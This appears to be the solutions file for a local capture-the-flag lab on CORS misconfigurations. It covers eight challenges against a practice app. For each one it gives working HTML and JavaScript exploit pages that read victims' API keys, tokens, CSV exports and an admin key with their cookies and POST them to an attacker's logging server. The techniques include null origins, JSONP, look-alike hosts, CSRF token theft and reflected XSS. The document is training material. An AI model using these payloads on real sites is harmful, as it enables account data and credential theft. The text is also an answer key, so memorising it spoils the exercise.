# Solutions · CORS misconfiguration (Pigeonpost)

Spoilers. Flags are random for every new container, so this file shows where each one lives and
how to reach it. `tests/solve.py` does the same over HTTP.

Dashboard and API: `http://127.0.0.1:8140` · Exploit server: `http://localhost:8141` ·
Status page: `http://127.0.0.1:8142`

Every solution is a page stored on the exploit server and sent to one customer. Two helpers are
used below. `SEND` posts text to the exploit server's log, `READ(url)` fetches with the visitor's
cookies and sends the answer:

```js
const SEND = t => fetch('http://localhost:8141/x', {method: 'POST', body: t});
const READ = url => fetch(url, {credentials: 'include'}).then(r => r.text()).then(SEND);
```

| # | Challenge | Send | Policy | Technique | Flag in |
|---|-----------|------|--------|-----------|---------|
| 1 | Account API | Maya | reflects any Origin, with credentials | plain credentialed fetch | `api_key` |
| 2 | Usage counter | Otto | no CORS, but JSONP | script tag with a callback | `sending_key` |
| 3 | Billing | Jules | allowlist with `null` | sandboxed frame | `invoice_token` |
| 4 | Domains v2 | Priya | Origin must start with `http://127.0.0.1` | look-alike host name | `domain_key` |
| 5 | Delivery agent | Hugo | `*` on a loopback service | fetch from his browser | `relay_password` |
| 6 | Team members | Bea | preflight allows PUT and JSON to anybody | cross-origin write | signing secret on `/team` |
| 7 | Subscriber export | Ilse | settings pages reflect the Origin | read the CSRF token, then POST | first lines of the CSV |
| 8 | Admin API | Wim | trusts ports 8140 to 8149 on 127.0.0.1 | XSS on the status page | `master_key` |

---

## 1 · Account API

```
curl -s -i http://127.0.0.1:8140/api/v1/account -H 'Origin: https://example.com'
Access-Control-Allow-Origin: https://example.com
Access-Control-Allow-Credentials: true
```

```html
<script>
const SEND = t => fetch('http://localhost:8141/x', {method: 'POST', body: t});
fetch('http://127.0.0.1:8140/api/v1/account', {credentials: 'include'}).then(r => r.text()).then(SEND);
</script>
```

## 2 · Usage counter

No `Access-Control-*` headers for any Origin. `?callback=grab` turns the answer into a script:

```html
<script>function grab(data) { fetch('http://localhost:8141/x', {method: 'POST', body: JSON.stringify(data)}); }</script>
<script src="http://127.0.0.1:8140/api/v1/usage?callback=grab"></script>
```

## 3 · Billing

`Origin: null` comes back in `Access-Control-Allow-Origin`. A sandboxed frame sends it:

```html
<iframe sandbox="allow-scripts" srcdoc="<script>
  fetch('http://127.0.0.1:8140/api/v1/billing', {credentials: 'include'}).then(r => r.text())
    .then(t => fetch('http://localhost:8141/x', {method: 'POST', body: t}));
</script>"></iframe>
```

## 4 · Domains (API v2)

`http://localhost:8141` is refused, `http://127.0.0.1.anything` is accepted: the check is "starts
with `http://127.0.0.1`". The exploit server also answers as `127.0.0.1.localhost:8141`:

```html
<script>
if (location.hostname === 'localhost') {
  location = 'http://127.0.0.1.localhost:8141' + location.pathname;
} else {
  fetch('http://127.0.0.1:8140/api/v2/domains', {credentials: 'include'}).then(r => r.text())
    .then(t => fetch('http://localhost:8141/x', {method: 'POST', body: t}));
}
</script>
```

## 5 · Delivery agent

`/docs`: the agent listens on `http://127.0.0.1:8149` on the operator's workstation, with no
login. From your machine the port is closed. From Hugo's browser it is open, and the agent sends
`Access-Control-Allow-Origin: *`:

```html
<script>
fetch('http://127.0.0.1:8149/').then(r => r.text())
  .then(t => fetch('http://localhost:8141/x', {method: 'POST', body: t}));
</script>
```

The front page lists `/v1/queue` and `/v1/config`. Send Hugo again for `/v1/config`.

## 6 · Team members

The signing secret is only shown on the team page of a member. The preflight of
`PUT /api/v1/team/members` allows any origin, `PUT` and `Content-Type`:

```html
<script>
fetch('http://127.0.0.1:8140/api/v1/team/members', {
  method: 'PUT', credentials: 'include', headers: {'Content-Type': 'application/json'},
  body: JSON.stringify({member: 'ME', role: 'member'})
});
</script>
```

Send Bea, then open `/team` in your own account.

## 7 · Subscriber export

`POST /settings/export` needs the token from the settings page. `/settings` reflects the Origin
with credentials, so the page and the token are readable:

```html
<script>
const APP = 'http://127.0.0.1:8140';
fetch(APP + '/settings', {credentials: 'include'}).then(r => r.text()).then(page => {
  const token = page.match(/name="csrf" value="([0-9a-f]+)"/)[1];
  return fetch(APP + '/settings/export', {method: 'POST', credentials: 'include',
    headers: {'Content-Type': 'application/x-www-form-urlencoded'}, body: 'csrf=' + token});
}).then(r => r.text()).then(t => fetch('http://localhost:8141/x', {method: 'POST', body: t}));
</script>
```

## 8 · Admin API

`/api/v1/admin/master` accepts `http://127.0.0.1:814x` and nothing else. The exploit server is
`localhost`, and refuses to answer on `127.0.0.1:8141`. The status page on port 8142 is in the
trusted range and prints `?incident=` as typed. A script that runs there may read the admin API:

```html
<script>
const payload = '<script>fetch("http://127.0.0.1:8140/api/v1/admin/master", {credentials: "include"})'
  + '.then(r => r.text()).then(t => fetch("http://localhost:8141/x", {method: "POST", body: t}))<\/script>';
location = 'http://127.0.0.1:8142/?incident=' + encodeURIComponent(payload);
</script>
```

Send Wim. Note `<\/script>`: a literal closing tag inside the string would end your own script.
